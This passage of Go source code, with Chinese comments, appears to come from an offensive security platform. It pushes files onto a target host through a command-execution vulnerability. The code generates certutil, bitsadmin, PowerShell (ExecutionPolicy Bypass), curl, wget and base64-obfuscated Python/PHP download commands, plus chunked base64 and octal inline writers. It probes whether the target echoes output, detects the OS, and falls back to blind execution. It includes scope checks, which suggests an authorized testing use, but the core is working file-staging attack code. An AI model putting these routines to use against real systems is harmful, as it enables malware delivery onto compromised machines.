	return `$c=New-Object Net.Sockets.TcpClient; try { $t=$c.ConnectAsync(` + cmdUploadPSQuote(host) + `,` +
		strconv.Itoa(port) + `); if ($t.Wait(6000) -and $c.Connected) { exit 0 } else { exit 1 } } catch { exit 1 }`
}

// buildCmdUploadDownload 返回：连通性检测核心命令（退出码 0=可达）、下载命令、展示名。
func buildCmdUploadDownload(method, osName, rawURL, remotePath, host string, port int) (checkCore, downloadCmd, label string, err error) {
	ub64 := base64.StdEncoding.EncodeToString([]byte(rawURL))
	pb64 := base64.StdEncoding.EncodeToString([]byte(remotePath))
	if osName == "windows" {
		switch method {
		case "powershell":
			check := `powershell -NoP -Command "` + cmdUploadPSNetCheck(host, port) + `"`
			dl := `powershell -NoP -ExecutionPolicy Bypass -Command "$ProgressPreference='SilentlyContinue'; Invoke-WebRequest -UseBasicParsing -Uri ` +
				cmdUploadPSQuote(rawURL) + ` -OutFile ` + cmdUploadPSQuote(remotePath) + `"`
			return check, dl, "PowerShell Invoke-WebRequest", nil
		case "certutil":
			check := `powershell -NoP -Command "` + cmdUploadPSNetCheck(host, port) + `"`
			dl := `certutil -urlcache -split -f ` + cmdUploadWinQuote(rawURL) + ` ` + cmdUploadWinQuote(remotePath)
			return check, dl, "certutil", nil
		case "bitsadmin":
			check := `powershell -NoP -Command "` + cmdUploadPSNetCheck(host, port) + `"`
			dl := `bitsadmin /transfer pojun-` + cmdUploadRandHex(3) + ` /download /priority normal ` +
				cmdUploadWinQuote(rawURL) + ` ` + cmdUploadWinQuote(remotePath)
			return check, dl, "bitsadmin", nil
		case "curl":
			check := `curl.exe -fsSI --connect-timeout 5 --max-time 8 -o nul ` + cmdUploadWinQuote(rawURL)
			dl := `curl.exe -fsSL --connect-timeout 5 --max-time 300 -o ` + cmdUploadWinQuote(remotePath) + ` ` + cmdUploadWinQuote(rawURL)
			return check, dl, "curl.exe", nil
		case "python_download":
			check := `python -c "import socket;socket.create_connection(('` + host + `',` + strconv.Itoa(port) + `),5)"`
			dl := `python -c "import base64,urllib.request;u=base64.b64decode('` + ub64 + `').decode();p=base64.b64decode('` + pb64 + `').decode();urllib.request.urlretrieve(u,p)"`
			return check, dl, "Python urllib", nil
		case "php_download":
			check := `php -r "$f=@fsockopen('` + host + `',` + strconv.Itoa(port) + `,$e,$s,5);exit($f?0:1);"`
			dl := `php -r "file_put_contents(base64_decode('` + pb64 + `'),file_get_contents(base64_decode('` + ub64 + `')));"`
			return check, dl, "PHP file_get_contents", nil
		default:
			return "", "", "", fmt.Errorf("方案 %s 不支持 Windows 目标", method)
		}
	}
	sh := cmdUploadShQuote
	switch method {
	case "wget":
		return `wget -q --spider -T 5 ` + sh(rawURL),
			`wget -q -O ` + sh(remotePath) + ` ` + sh(rawURL), "wget", nil
	case "curl":
		return `curl -fsSI --connect-timeout 5 --max-time 8 -o /dev/null ` + sh(rawURL),
			`curl -fsSL --connect-timeout 5 --max-time 300 -o ` + sh(remotePath) + ` ` + sh(rawURL), "curl", nil
	case "busybox_wget":
		return `busybox wget -q --spider -T 5 ` + sh(rawURL),
			`busybox wget -q -O ` + sh(remotePath) + ` ` + sh(rawURL), "busybox wget", nil
	case "python_download":
		check := `python3 -c 'import socket;socket.create_connection(("` + host + `",` + strconv.Itoa(port) + `),5)'`
		dl := `python3 -c 'import base64,urllib.request;u=base64.b64decode("` + ub64 + `").decode();p=base64.b64decode("` + pb64 + `").decode();urllib.request.urlretrieve(u,p)'`
		return check, dl, "Python3 urllib", nil
	case "php_download":
		check := `php -r '$f=@fsockopen("` + host + `",` + strconv.Itoa(port) + `,$e,$s,5);exit($f?0:1);'`
		dl := `php -r 'file_put_contents(base64_decode("` + pb64 + `"),file_get_contents(base64_decode("` + ub64 + `")));'`
		return check, dl, "PHP file_get_contents", nil
	default:
		return "", "", "", fmt.Errorf("方案 %s 不支持 Linux 目标", method)
	}
}

func (e *cmdUploadEngine) tryDownload(ctx context.Context, method string) (success, verified bool, err error) {
	host, port, err := cmdUploadURLHostPort(e.opts.DownloadURL)
	if err != nil {
		e.addStep("远程下载失败", "", "failed", err.Error())
		return false, false, nil
	}
	checkCore, dlCmd, label, err := buildCmdUploadDownload(method, e.os, e.opts.DownloadURL, e.opts.RemotePath, host, port)
	if err != nil {
		e.addStep("远程下载方案不可用："+method, "", "failed", err.Error())
		return false, false, nil
	}
	nonce := cmdUploadRandHex(4)
	okMarker := "POJUN_NET_OK_" + nonce
	failMarker := "POJUN_NET_FAIL_" + nonce
	if e.echoCapable {
		checkCmd := checkCore + " && echo " + okMarker + " || echo " + failMarker
		body, status, err := e.sendCommand(ctx, checkCmd)
		if err != nil {
			e.addStep("连通性检测："+label, checkCmd, "failed", err.Error())
			return false, false, err
		}
		if !strings.Contains(body, okMarker) {
			e.addStep("连通性检测："+label, checkCmd, "failed",
				fmt.Sprintf("目标无法连通远程下载地址（HTTP %d）", status))
			return false, false, nil
		}
		e.addStep("连通性检测："+label, checkCmd, "ok", "远程下载地址可达，开始下载")
		_, status, err = e.sendCommand(ctx, dlCmd)
		if err != nil {
			e.addStep("下载尝试："+label, dlCmd, "failed", err.Error())
			return false, false, err
		}
		if !e.opts.Verify {
			e.addStep("下载命令已发送："+label, dlCmd, "ok", fmt.Sprintf("HTTP %d，未启用校验", status))
			return true, false, nil
		}
		ok, detail := e.verifyRemote(ctx)
		if ok {
			e.addStep("下载并校验："+label, dlCmd, "ok", detail)
			return true, true, nil
		}
		e.addStep("下载尝试："+label, dlCmd, "failed", "下载命令已发送但校验失败："+detail)
		return false, false, nil
	}
	// 盲执行：把连通性检测与下载串成一条命令，连通性检测失败时不会执行下载。
	combined := checkCore + " && " + dlCmd
	_, _, err = e.sendCommand(ctx, combined)
	if err != nil {
		e.addStep("连通性检测+下载（盲执行）："+label, combined, "failed", err.Error())
		return false, false, err
	}
	e.addStep("连通性检测+下载（盲执行）："+label, combined, "ok",
		"目标无命令回显：已按“先检测连通性、可达后才下载”发送组合命令，但无法自动确认落盘结果")
	return true, false, nil
}

// ---------------------------------------------------------------------------
// 内联写入方案
// ---------------------------------------------------------------------------

type cmdUploadInlineCommand struct {
	Title   string
	Command string
	Chunk   bool
}

func cmdUploadSplitB64(b64 string, chunkSize int) []string {
	if chunkSize < 4 {
		chunkSize = 4
	}
	chunkSize -= chunkSize % 4
	var out []string
	for len(b64) > 0 {
		n := chunkSize
		if n > len(b64) {
			n = len(b64)
		}
		out = append(out, b64[:n])
		b64 = b64[n:]
	}
	return out
}

func cmdUploadB64TempPath(remotePath string) string {
	return remotePath + "." + cmdUploadRandHex(3) + ".b64"
}

func buildCmdUploadInlineCommands(method, osName, remotePath string, data []byte, chunkSize int, cleanup bool) ([]cmdUploadInlineCommand, error) {
	b64 := base64.StdEncoding.EncodeToString(data)
	pathB64 := base64.StdEncoding.EncodeToString([]byte(remotePath))
	chunks := cmdUploadSplitB64(b64, chunkSize)
	sh := cmdUploadShQuote
	var cmds []cmdUploadInlineCommand
	switch method {
	case "echo_base64":
		if osName != "linux" {
			return nil, fmt.Errorf("方案 echo_base64 仅支持 Linux 目标")
		}
		if len(chunks) == 1 {
			cmds = append(cmds, cmdUploadInlineCommand{
				Title:   "base64 写入（单次）",
				Command: `printf '%s' ` + sh(chunks[0]) + ` | base64 -d > ` + sh(remotePath),
			})
			return cmds, nil
		}
		tmp := cmdUploadB64TempPath(remotePath)
		for i, chunk := range chunks {
			op := ">>"
			if i == 0 {
				op = ">"
			}
			cmds = append(cmds, cmdUploadInlineCommand{
				Title:   "base64 临时文件分片",
				Command: `printf '%s' ` + sh(chunk) + ` ` + op + ` ` + sh(tmp),
				Chunk:   true,
			})
		}
		decode := `base64 -d ` + sh(tmp) + ` > ` + sh(remotePath)
		if cleanup {
			decode += ` && rm -f ` + sh(tmp)
		}
		cmds = append(cmds, cmdUploadInlineCommand{Title: "base64 解码落盘", Command: decode})
		return cmds, nil
	case "printf_hex":
		if osName != "linux" {
			return nil, fmt.Errorf("方案 printf_hex 仅支持 Linux 目标")
		}
		bytesPer := chunkSize / 5
		if bytesPer < 16 {
			bytesPer = 16
		}
		for off := 0; off < len(data); off += bytesPer {
			end := off + bytesPer
			if end > len(data) {
				end = len(data)
			}
			var sb strings.Builder
			for _, b := range data[off:end] {
				sb.WriteString(fmt.Sprintf(`\0%03o`, b))
			}
			op := ">>"
			if off == 0 {
				op = ">"
			}
			cmds = append(cmds, cmdUploadInlineCommand{
				Title:   "printf 八进制分片",
				Command: `printf '%b' ` + sh(sb.String()) + ` ` + op + ` ` + sh(remotePath),
				Chunk:   true,
			})
		}
		return cmds, nil
	case "certutil_base64":
		if osName != "windows" {
			return nil, fmt.Errorf("方案 certutil_base64 仅支持 Windows 目标")
		}
		tmp := cmdUploadB64TempPath(remotePath)
		for i, chunk := range chunks {
			op := ">>"
			if i == 0 {
				op = ">"
			}
			// echo 的分片不换行 base64 字符集安全；> 紧跟分片可避免尾部多余空格。
			cmds = append(cmds, cmdUploadInlineCommand{
				Title:   "echo 写入 base64 临时文件",
				Command: `echo ` + chunk + op + `"` + tmp + `"`,
				Chunk:   true,
			})
		}
		decode := `del /f /q "` + remotePath + `" >nul 2>&1 & certutil -decode "` + tmp + `" "` + remotePath + `"`
		if cleanup {
			decode += ` & del /f /q "` + tmp + `" >nul 2>&1`
		}
		cmds = append(cmds, cmdUploadInlineCommand{Title: "certutil 解码落盘", Command: decode})
		return cmds, nil
	case "powershell_base64":
		if osName != "windows" {
			return nil, fmt.Errorf("方案 powershell_base64 仅支持 Windows 目标")
		}
		tmp := cmdUploadB64TempPath(remotePath)
		for i, chunk := range chunks {
			op := ">>"
			if i == 0 {
				op = ">"
			}
			cmds = append(cmds, cmdUploadInlineCommand{
				Title:   "echo 写入 base64 临时文件",
				Command: `echo ` + chunk + op + `"` + tmp + `"`,
				Chunk:   true,
			})
		}
		decode := `powershell -NoP -Command "[IO.File]::WriteAllBytes(` + cmdUploadPSQuote(remotePath) +
			`,[Convert]::FromBase64String((Get-Content -Raw -LiteralPath ` + cmdUploadPSQuote(tmp) + `)))"`
		if cleanup {
			decode += ` & del /f /q "` + tmp + `" >nul 2>&1`
		}
		cmds = append(cmds, cmdUploadInlineCommand{Title: "PowerShell 解码落盘", Command: decode})
		return cmds, nil
	case "python_base64":
		for i, chunk := range chunks {
			mode := "ab"
			if i == 0 {
				mode = "wb"
			}
			script := `import base64;open(base64.b64decode(` + `"` + pathB64 + `"` + `).decode(),` + `"` + mode + `"` +
				`).write(base64.b64decode(` + `"` + chunk + `"` + `))`
			var cmd string
			if osName == "windows" {
				script = strings.ReplaceAll(script, `"`, `'`)
				cmd = `python -c "` + script + `"`
			} else {
				cmd = `python3 -c '` + script + `'`
			}
			cmds = append(cmds, cmdUploadInlineCommand{
				Title:   "python base64 分片写入",
				Command: cmd,
				Chunk:   true,
			})
		}
		return cmds, nil
	case "php_base64":
		for i, chunk := range chunks {
			suffix := ""
			if i > 0 {
				suffix = ",FILE_APPEND"
			}
			if osName == "windows" {
				script := `file_put_contents(base64_decode('` + pathB64 + `'),base64_decode('` + chunk + `')` + suffix + `);`
				cmds = append(cmds, cmdUploadInlineCommand{
					Title:   "php base64 分片写入",
					Command: `php -r "` + script + `"`,
					Chunk:   true,
				})
			} else {
				script := `file_put_contents(base64_decode("` + pathB64 + `"),base64_decode("` + chunk + `")` + suffix + `);`
				cmds = append(cmds, cmdUploadInlineCommand{
					Title:   "php base64 分片写入",
					Command: `php -r '` + script + `'`,
					Chunk:   true,
				})
			}
		}
		return cmds, nil
	default:
		return nil, fmt.Errorf("方案 %s 不是内联写入方案", method)
	}
}

func (e *cmdUploadEngine) tryInline(ctx context.Context, method string) (success, verified bool, err error) {
	cmds, err := buildCmdUploadInlineCommands(method, e.os, e.opts.RemotePath, e.opts.Data, e.opts.ChunkSize, e.opts.Cleanup)
	if err != nil {
		e.addStep("内联写入方案不可用："+method, "", "failed", err.Error())
		return false, false, nil
	}
	total := len(cmds)
	chunks := 0
	for _, c := range cmds {
		if c.Chunk {
			chunks++
		}
	}
	e.report("inline:"+method, 0, total, fmt.Sprintf("开始内联写入（%s），共 %d 条命令 / %d 个分片", method, total, chunks))
	for i, c := range cmds {
		if err := ctx.Err(); err != nil {
			return false, false, err
		}
		_, status, sendErr := e.sendCommand(ctx, c.Command)
		if sendErr != nil {
			e.addStep(c.Title, c.Command, "failed", sendErr.Error())
			return false, false, sendErr
		}
		if c.Chunk {
			e.report("inline:"+method, i+1, total, fmt.Sprintf("分片 %d/%d 已发送（%s）", i+1, total, method))
		} else {
			detail := fmt.Sprintf("HTTP %d", status)
			e.addStep(c.Title, c.Command, "ok", detail)
			e.report("inline:"+method, i+1, total, fmt.Sprintf("%s 已发送", c.Title))
		}
	}
	e.addStep("内联写入完成", "", "ok", fmt.Sprintf("已发送 %d 条命令（%s）", total, method))
	if e.opts.Verify && e.echoCapable {
		ok, detail := e.verifyRemote(ctx)
		if ok {
			e.addStep("文件校验", "", "ok", detail)
			return true, true, nil
		}
		e.addStep("文件校验", "", "failed", detail)
		return false, false, nil
	}
	if !e.echoCapable {
		e.warnings = append(e.warnings, "目标命令执行无回显，无法自动校验上传结果")
	}
	if !e.opts.Verify {
		e.warnings = append(e.warnings, "已关闭上传后校验")
	}
	return true, false, nil
}

// ---------------------------------------------------------------------------
// 候选方案编排与执行
// ---------------------------------------------------------------------------

func cmdUploadAvailableCandidates(osName string, size int64, echoCapable, hasDownloadURL bool) []string {
	var downloads []string
	if osName == "windows" {
		downloads = []string{"powershell", "certutil", "curl", "bitsadmin", "python_download", "php_download"}
	} else {
		downloads = []string{"wget", "curl", "busybox_wget", "python_download", "php_download"}
	}
	if !hasDownloadURL {
		downloads = nil
	}
	if osName == "windows" {
		inlineSmall := []string{"certutil_base64", "powershell_base64"}
		inlineFallback := []string{"certutil_base64", "powershell_base64"}
		if size <= cmdUploadInlineSmallLimit {
			return append(append(append([]string{}, inlineSmall...), downloads...), inlineFallback...)
		}
		return append(append([]string{}, downloads...), inlineFallback...)
	}
	inlineSmall := []string{"echo_base64", "printf_hex"}
	if !echoCapable && size <= 4096 {
		// 纯 shell printf 八进制写入不依赖 base64 等外部命令，盲执行时最稳。
		inlineSmall = []string{"printf_hex", "echo_base64"}
	}
	inlineFallback := []string{"echo_base64", "python_base64", "php_base64", "printf_hex"}
	if size <= cmdUploadInlineSmallLimit {
		return append(append(append([]string{}, inlineSmall...), downloads...), inlineFallback...)
	}
	return append(append([]string{}, downloads...), inlineFallback...)
}

func cmdUploadDedupStrings(in []string) []string {
	seen := map[string]bool{}
	out := make([]string, 0, len(in))
	for _, s := range in {
		if seen[s] {
			continue
		}
		seen[s] = true
		out = append(out, s)
	}
	return out
}

func (s *Server) cmdUploadRun(ctx context.Context, opts cmdUploadOptions, progress cmdUploadProgress) cmdUploadResult {
	started := time.Now()
	res := cmdUploadResult{Steps: []cmdUploadStep{}, RemotePath: opts.RemotePath, FileName: opts.FileName, FileSize: int64(len(opts.Data))}
	normalized, tpl, err := validateCmdUploadRequest(opts)
	if err != nil {
		res.Error = err.Error()
		return res
	}
	opts = normalized
	res.RemotePath = opts.RemotePath
	res.FileName = opts.FileName
	res.FileSize = int64(len(opts.Data))
	res.DownloadURL = opts.DownloadURL
	res.SHA256 = cmdUploadSHA256Hex(opts.Data)
	res.MD5 = cmdUploadMD5Hex(opts.Data)

	// 用占位命令构造一次请求以得到最终目标 URL 并做任务/scope 硬校验。
	probeReq := tpl.render("id", opts)
	if err := s.cmdUploadTaskCheck(opts.TaskID); err != nil {
		res.Error = err.Error()
		return res
	}
	if err := s.cmdUploadScopeCheck(opts.TaskID, probeReq.URL, "target"); err != nil {
		res.Error = err.Error()
		return res
	}
	if opts.DownloadURL != "" {
		if err := s.cmdUploadScopeCheck(opts.TaskID, opts.DownloadURL, "download"); err != nil {
			res.Error = err.Error()
			return res
		}
	}

	eng := &cmdUploadEngine{
		srv:       s,
		opts:      opts,
		tpl:       tpl,
		sha256Hex: res.SHA256,
		md5Hex:    res.MD5,
		size:      res.FileSize,
		progress:  progress,
	}
	eng.transport = s.cmdUploadTransport(opts)
	eng.client = &http.Client{
		Transport: eng.transport,
		CheckRedirect: func(*http.Request, []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
	defer eng.transport.CloseIdleConnections()

	echoCapable, probeErr := eng.probeEcho(ctx)
	eng.echoCapable = echoCapable
	res.EchoCapable = echoCapable
	if probeErr != nil {
		res.Steps = eng.steps
		res.Warnings = eng.warnings
		res.Error = "命令执行请求失败: " + probeErr.Error()
		res.Timing = map[string]int64{"total": time.Since(started).Milliseconds()}
		return res
	}
	eng.os = eng.detectOS(ctx)
	res.OS = eng.os
	eng.report("", 0, 0, fmt.Sprintf("目标系统: %s；命令回显: %s", eng.os, map[bool]string{true: "支持", false: "不支持"}[echoCapable]))

	var candidates []string
	if opts.Method != "auto" {
		spec, _ := cmdUploadFindSpec(opts.Method)
		if !cmdUploadMethodSupportedForOS(spec, eng.os) {
			res.Error = fmt.Sprintf("方案 %s 不支持 %s 目标（可选: %s）", opts.Method, eng.os, strings.Join(cmdUploadMethodNames(eng.os), ", "))
			res.Steps = eng.steps
			res.Warnings = eng.warnings
			return res
		}
		candidates = []string{opts.Method}
	} else {
		if opts.DownloadURL == "" {
			eng.warnings = append(eng.warnings, "未提供远程下载地址：自动模式跳过 wget/curl/PowerShell 等远程下载方案，仅使用内联写入")
			eng.addStep("选择上传方案", "", "info", "未提供远程下载地址，跳过下载方案")
		}
		candidates = cmdUploadDedupStrings(cmdUploadAvailableCandidates(eng.os, eng.size, eng.echoCapable, opts.DownloadURL != ""))
		eng.report("", 0, 0, "自动方案候选顺序: "+strings.Join(candidates, " -> "))
	}

	downloadBlocked := false
	for _, method := range candidates {
		if err := ctx.Err(); err != nil {
			res.Error = "已取消上传"
			break
		}
		spec, _ := cmdUploadFindSpec(method)
		if spec.Download {
			if downloadBlocked && opts.Method == "auto" {
				eng.report("", 0, 0, "远程下载请求出现传输错误，跳过剩余下载方案: "+method)
				continue
			}
			if opts.DownloadURL == "" {
				eng.addStep("跳过远程下载："+method, "", "info", "未提供远程下载地址")
				continue
			}
			ok, verified, err := eng.tryDownload(ctx, method)
			if err != nil {
				if errors.Is(err, context.Canceled) || errors.Is(err, context.DeadlineExceeded) && ctx.Err() != nil {
					res.Error = "已取消上传"
					break
				}
				if opts.Method == "auto" {
					downloadBlocked = true
					eng.report("", 0, 0, "远程下载请求失败，跳过剩余下载方案: "+err.Error())
					continue
				}
				eng.addStep("远程下载失败："+method, "", "failed", err.Error())
				break
			}
			if ok {
				res.Success = true
				res.Verified = verified
				res.Method = method
				if verified {
					res.Message = fmt.Sprintf("上传成功并已校验（方案: %s）", method)
				} else {
					res.Message = fmt.Sprintf("上传命令已执行（方案: %s），未能自动校验落盘内容", method)
				}
				break
			}
			continue
		}
		ok, verified, err := eng.tryInline(ctx, method)
		if err != nil {
			if ctx.Err() != nil {
				res.Error = "已取消上传"
				break
			}
			eng.addStep("内联写入失败："+method, "", "failed", err.Error())
			continue
		}
		if ok {
			res.Success = true
			res.Verified = verified
			res.Method = method
			if verified {
				res.Message = fmt.Sprintf("上传成功并已校验（方案: %s）", method)
			} else {
				res.Message = fmt.Sprintf("上传命令已执行（方案: %s），未能自动校验落盘内容", method)
			}
			break
		}
	}
	if !res.Success && res.Error == "" {
		if ctx.Err() != nil {
			res.Error = "已取消上传"
		} else if eng.lastFailure != "" {
			res.Error = "所有上传方案均失败：" + eng.lastFailure
		} else {
			res.Error = "上传失败"
		}
	}
	if res.Success && res.Method == "" {
		res.Method = opts.Method
	}
	res.Steps = eng.steps
	res.Warnings = eng.warnings
	res.Timing = map[string]int64{"total": time.Since(started).Milliseconds()}
	return res
}
